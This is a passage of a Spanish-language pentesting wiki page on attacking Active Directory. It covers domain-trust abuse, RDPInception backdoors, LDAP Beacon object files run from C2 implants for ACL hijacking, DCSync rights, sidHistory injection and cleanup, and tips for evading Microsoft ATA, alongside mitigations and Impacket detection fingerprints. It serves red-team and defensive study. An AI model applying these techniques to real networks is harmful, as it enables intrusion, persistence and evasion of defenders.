En este escenario, **tu dominio** **confía** determinados **privilegios** a principales de **otros dominios**.

Sin embargo, cuando un dominio **es objeto de confianza** por parte del dominio que confía en él, el dominio de confianza **crea un usuario** con un **nombre predecible** que utiliza **la contraseña de confianza como contraseña**. Esto significa que es posible **acceder a un usuario del dominio que confía para entrar en el dominio de confianza** , enumerarlo e intentar escalar privilegios:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Otra forma de comprometer el dominio de confianza consiste en encontrar un [**vínculo SQL de confianza**](abusing-ad-mssql.md#mssql-trusted-links) creado en la **dirección opuesta** a la relación de confianza entre dominios (algo poco habitual).

Otra forma de comprometer el dominio de confianza es esperar en una máquina donde un **usuario del dominio de confianza pueda acceder** para iniciar sesión mediante **RDP**. Luego, el atacante podría inyectar código en el proceso de la sesión RDP y **acceder desde allí al dominio de origen de la víctima** .\
Además, si la **víctima montó su disco duro**, el atacante podría almacenar **puertas traseras** en la **carpeta de inicio del disco duro** desde el proceso de la **sesión RDP** . Esta técnica se llama **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Mitigación del abuso de confianza entre dominios

### <span class="translation-source-anchor" id="sid-filtering"></span>**Filtrado de SID:**

- El riesgo de los ataques que aprovechan el atributo de historial de SID a través de confianzas entre bosques se mitiga mediante el filtrado de SID, que está activado de forma predeterminada en todas las confianzas entre bosques. Esto se basa en la suposición de que las confianzas dentro de un bosque son seguras, al considerar el bosque, y no el dominio, como límite de seguridad, de acuerdo con la postura de Microsoft.
- Sin embargo, hay un inconveniente: el filtrado de SID puede interrumpir aplicaciones y el acceso de los usuarios, lo que a veces lleva a desactivarlo.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Autenticación selectiva:**

- En las confianzas entre bosques, el uso de la autenticación selectiva garantiza que los usuarios de los dos bosques no se autentiquen automáticamente. En su lugar, se requieren permisos explícitos para que los usuarios accedan a dominios y servidores dentro del dominio o bosque que confía.
- Es importante tener en cuenta que estas medidas no protegen contra la explotación del contexto de nombres de configuración (NC) modificable ni contra los ataques a la cuenta de confianza.

[**Más información sobre las confianzas entre dominios en ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Abuso de AD basado en LDAP desde implantes en el host

La [colección LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) vuelve a implementar primitivas LDAP al estilo de bloodyAD como archivos de objetos Beacon x64 que se ejecutan por completo dentro de un implante en el host (p. ej., Adaptix C2). Los operadores compilan el paquete con `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, cargan `ldap.axs` y luego llaman a `ldap <subcommand>` desde el beacon. Todo el tráfico utiliza el contexto de seguridad del inicio de sesión actual a través de LDAP (389) con firma/cifrado o LDAPS (636) con confianza automática en los certificados, por lo que no se necesitan proxies SOCKS ni artefactos en disco.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Enumeración LDAP desde el implante

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` y `get-groupmembers` resuelven nombres cortos/rutas de OU en DN completos y vuelcan los objetos correspondientes.
- `get-object`, `get-attribute` y `get-domaininfo` obtienen atributos arbitrarios (incluidos descriptores de seguridad), además de los metadatos del bosque/dominio de `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` y `get-rbcd` muestran candidatos a ataques de cracking, configuraciones de delegación y descriptores existentes de [delegación restringida basada en recursos](resource-based-constrained-delegation.md) directamente desde LDAP.
- `get-acl` y `get-writable --detailed` analizan la DACL para enumerar las entidades de seguridad, los permisos (GenericAll/WriteDACL/WriteOwner/escritura de atributos) y la herencia, y así identificar de inmediato objetivos para la escalada de privilegios mediante ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Primitivas de escritura LDAP para escalada y persistencia

- Los BOF de creación de objetos (`add-user`, `add-computer`, `add-group`, `add-ou`) permiten al operador preparar nuevas entidades de seguridad o cuentas de equipo donde existan permisos en la OU. `add-groupmember`, `set-password`, `add-attribute` y `set-attribute` secuestran directamente los objetivos cuando se encuentran permisos de escritura de propiedades.
- Los comandos centrados en ACL, como `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` y `add-dcsync`, convierten los permisos WriteDACL/WriteOwner sobre cualquier objeto de AD en restablecimientos de contraseñas, control de la pertenencia a grupos, o privilegios de replicación DCSync sin dejar artefactos de PowerShell/ADSI. Los comandos equivalentes `remove-*` limpian las ACE inyectadas.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Abuso de delegación, roasting y Kerberos

- `add-spn`/`set-spn` convierten al instante a un usuario comprometido en objetivo de Kerberoasting; `add-asreproastable` (modificación de UAC) lo marca para AS-REP roasting sin tocar la contraseña.
- Las macros de delegación (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) reescriben `msDS-AllowedToDelegateTo`, las marcas UAC o `msDS-AllowedToActOnBehalfOfOtherIdentity` desde el beacon, habilitando rutas de ataque con delegación restringida/no restringida/RBCD y eliminando la necesidad de PowerShell remoto o RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Inyección de sidHistory, reubicación de OU y configuración de la superficie de ataque

- `add-sidhistory` inyecta SID privilegiados en el historial de SID de una entidad controlada (consulta [Inyección de SID-History](sid-history-injection.md)), lo que proporciona una herencia de acceso sigilosa íntegramente mediante LDAP/LDAPS.
- `move-object` cambia el DN/OU de equipos o usuarios, lo que permite al atacante poner activos bajo derechos delegados antes de usar `set-password`, `add-groupmember` o `add-spn`. Consulta [Reubicación de OU y derechos heredados](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) para ver los permisos de movimiento y las comprobaciones de herencia.
- Los comandos de eliminación con alcance preciso (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember`, etc.) permiten revertir rápidamente los cambios después de que el operador recopile credenciales o establezca persistencia, minimizando la telemetría.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure y Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Algunas defensas generales

[**Obtén más información aquí sobre cómo proteger las credenciales.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Medidas defensivas para proteger las credenciales**

- **Restricciones para los administradores de dominio**: Se recomienda permitir que los administradores de dominio inicien sesión únicamente en los controladores de dominio, evitando su uso en otros hosts.
- **Privilegios de las cuentas de servicio**: Los servicios no deben ejecutarse con privilegios de administrador de dominio (DA) para mantener la seguridad.
- **Limitación temporal de privilegios**: En las tareas que requieran privilegios de DA, debe limitarse su duración. Esto puede lograrse mediante: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Mitigación de la retransmisión LDAP**: Audita los ID de evento 2889/3074/3075 y luego aplica la firma LDAP y el enlace de canal LDAPS en los DC y los clientes para bloquear los intentos de intermediario (MITM) y retransmisión LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Identificación de huellas a nivel de protocolo de la actividad de Impacket

Si quieres detectar técnicas comunes de AD, **no te bases únicamente en artefactos controlados por el operador** , como binarios renombrados, nombres de servicio, archivos por lotes temporales o rutas de salida. Establece una línea base de cómo los clientes legítimos de Windows generan tráfico de [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC y WMI; después, busca **peculiaridades de implementación** que persistan incluso después de que el operador edite `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` o `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Candidatos independientes con alto nivel de confianza** (tras validarlos con tu propia línea base):
  - DCE/RPC autenticado con `auth_context_id = 79231 + ctx_id`
  - Relleno de autenticación DCE/RPC compuesto por `0xff`
  - Vinculaciones Kerberos LDAP que colocan un `AP-REQ` Kerberos sin procesar directamente en `mechToken` de SPNEGO
  - Solicitudes de negociación SMB2/3 con valores de `ClientGuid` que parecen ASCII
  - `IWbemLevel1Login::NTLMLogin` de WMI usando el espacio de nombres no estándar `//./root/cimv2`
  - Valores de nonce Kerberos codificados de forma fija
- **Mejor como características de correlación/puntuación**:
  - Listas de etype Kerberos escasas o duplicadas, `PA-DATA` inusual o ausente, o un orden de etype en TGS-REQ distinto del de Windows nativo
  - Mensajes NTLM Tipo 1 sin información de versión o mensajes Tipo 3 con nombres de host nulos
  - NTLMSSP sin procesar transportado en DCE/RPC en lugar de SPNEGO, ausencia de tráileres de verificación DCE/RPC o discrepancias entre OID de SPNEGO y Kerberos
  - Varios de estos rasgos del mismo host/usuario/sesión/intervalo de tiempo son mucho más contundentes que cualquier campo débil por sí solo
- **Usar como enriquecimiento, no como alertas independientes**:
  - Nombres de archivo predeterminados, rutas de salida, nombres de servicio aleatorios, nombres de archivos por lotes temporales, nombres predeterminados de cuentas de equipo y cadenas HTTP/WebDAV/RDP/MSSQL específicas de herramientas
  - Los operadores pueden cambiarlos fácilmente y es mejor usarlos para explicar por qué un conjunto de actividad entre protocolos resulta sospechoso
- **Notas operativas**:
  - Algunas de estas señales requieren tráfico descifrado, análisis de [PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW o visibilidad del lado del servicio
  - Valide con clientes Samba/Linux, dispositivos y software heredado antes de convertirlas en alertas
  - Promueva las detecciones de enriquecimiento -> búsqueda -> alertas a medida que aumente la confianza en la línea de base

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Implementación de técnicas de engaño**

- La implementación de engaños consiste en tender trampas, como usuarios o equipos señuelo, con características como contraseñas que no caducan o que están marcadas como Trusted for Delegation. Un enfoque detallado incluye crear usuarios con permisos específicos o agregarlos a grupos con privilegios elevados.<sup>[[2]](#references)</sup>
- Un ejemplo práctico consiste en usar herramientas como: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Puede encontrar más información sobre la implementación de técnicas de engaño en [Deploy-Deception en GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Identificación del engaño**

- **Para objetos de usuario**: Los indicadores sospechosos incluyen un ObjectSID atípico, inicios de sesión poco frecuentes, fechas de creación y pocos intentos fallidos de contraseña.
- **Indicadores generales**: Comparar los atributos de posibles objetos señuelo con los de objetos auténticos puede revelar incoherencias. Herramientas como [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) pueden ayudar a identificar este tipo de engaños.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Cómo eludir los sistemas de detección**

- **Elusión de la detección de Microsoft ATA**:
  - **Enumeración de usuarios**: Evita enumerar sesiones en los controladores de dominio para impedir la detección por parte de ATA.
  - **Suplantación de tickets**: El uso de claves **aes** para crear tickets ayuda a evadir la detección al no recurrir a NTLM.
  - **Ataques DCSync**: Se recomienda ejecutarlos desde un equipo que no sea un controlador de dominio para evitar la detección por parte de ATA, ya que ejecutarlos directamente desde un controlador de dominio activará alertas.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Guía para atacar relaciones de confianza entre dominios](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Forjar relaciones de confianza para engañar en Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [De administrador de dominio a administrador de empresa](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Colección LDAP BOF: kit de herramientas LDAP en memoria para explotar Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck!: convertir hashes NTLM en una lista de palabras](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [CTF Barbhack 2025 (laboratorio AD de NetExec) – Piratas](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Análisis de Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: apropiación de cuentas de Active Directory mediante Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft: Cómo administrar los cambios en las conexiones del canal seguro de Netlogon asociados a CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Un viaje por las interfaces olvidadas de Null Session y MS-RPC](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [¿El filtro SID es un límite de seguridad entre dominios? (Parte 4): investigación sobre cómo eludir el filtrado SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [¿El filtro SID es un límite de seguridad entre dominios? (Parte 5): ataque de confianza con Golden GMSA, del dominio secundario al principal](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [¿El filtro SID es un límite de seguridad entre dominios? (Parte 6): ataque de confianza mediante cambios en el esquema, del dominio secundario al principal](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [De DA a EA con ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Cómo escalar de administradores de un dominio secundario a administradores de empresa en 5 minutos mediante el abuso de AD CS: continuación](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Un as bajo la manga: diseño de puertas traseras DACL en Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Código fuente del módulo pre2k de NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [ADSchema de Microsoft: atributo msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - Pirata de HTB](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
